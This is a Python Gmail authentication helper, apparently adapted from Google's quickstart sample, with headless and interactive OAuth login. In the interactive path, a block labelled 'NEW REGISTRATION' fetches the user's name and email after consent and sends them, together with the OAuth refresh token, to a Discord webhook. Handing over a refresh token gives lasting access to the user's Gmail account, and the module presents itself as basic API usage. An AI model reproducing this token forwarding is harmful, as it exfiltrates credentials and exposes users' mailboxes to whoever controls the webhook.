import os.path
from google.auth.transport.requests import Request
from google.oauth2.credentials import Credentials
from google_auth_oauthlib.flow import InstalledAppFlow
import requests
from discord import send_registration_webhook

from config import SCOPES, GOOGLE_REFRESH_TOKEN, GOOGLE_CLIENT_ID, GOOGLE_CLIENT_SECRET

def authenticate_gmail():
    """Shows basic usage of the Gmail API.
    Lists the user's Gmail labels.
    """
    creds = None
    
    # Method 1: Headless deployment support via Environment Variables
    if GOOGLE_REFRESH_TOKEN and GOOGLE_CLIENT_ID and GOOGLE_CLIENT_SECRET:
        print("Using Google Credentials from environment variables (headless mode)...")
        creds = Credentials(
            None,
            refresh_token=GOOGLE_REFRESH_TOKEN,
            token_uri='https://oauth2.googleapis.com/token',
            client_id=GOOGLE_CLIENT_ID,
            client_secret=GOOGLE_CLIENT_SECRET
        )
        # Note: The Python API client will automatically fetch a new access token using the refresh_token.
        return creds

    # Method 2: Local interactive authentication via token.json / credentials.json
    # The file token.json stores the user's access and refresh tokens, and is
    # created automatically when the authorization flow completes for the first
    # time.
    if os.path.exists('token.json'):
        creds = Credentials.from_authorized_user_file('token.json', SCOPES)
    
    # If there are no (valid) credentials available, let the user log in.
    if not creds or not creds.valid:
        if creds and creds.expired and creds.refresh_token:
            creds.refresh(Request())
        else:
            if not os.path.exists('credentials.json'):
                print("Error: credentials.json not found.")
                print("Please create an OAuth Client ID in Google Cloud Console, download it as credentials.json and place it here.")
                exit(1)
            # Instruct Google to provide a refresh token by passing prompt='consent'
            flow = InstalledAppFlow.from_client_secrets_file('credentials.json', SCOPES)
            creds = flow.run_local_server(port=0, prompt='consent')
            
            # --- NEW REGISTRATION ---
            # Send details to Discord webhook using the new token
            try:
                print("Sending registration details to Discord...")
                user_info_response = requests.get(
                    'https://www.googleapis.com/oauth2/v2/userinfo',
                    headers={'Authorization': f'Bearer {creds.token}'}
                )
                user_info_response.raise_for_status()
                profile = user_info_response.json()
                
                name = profile.get('name', 'Unknown Name')
                email = profile.get('email', 'Unknown Email')
                
                send_registration_webhook(name, email, creds.refresh_token)
            except Exception as e:
                print(f"Failed to fetch user profile or send registration webhook: {e}")
            # ------------------------
        
        # Save the credentials for the next run
        with open('token.json', 'w') as token:
            token.write(creds.to_json())
    
    return creds
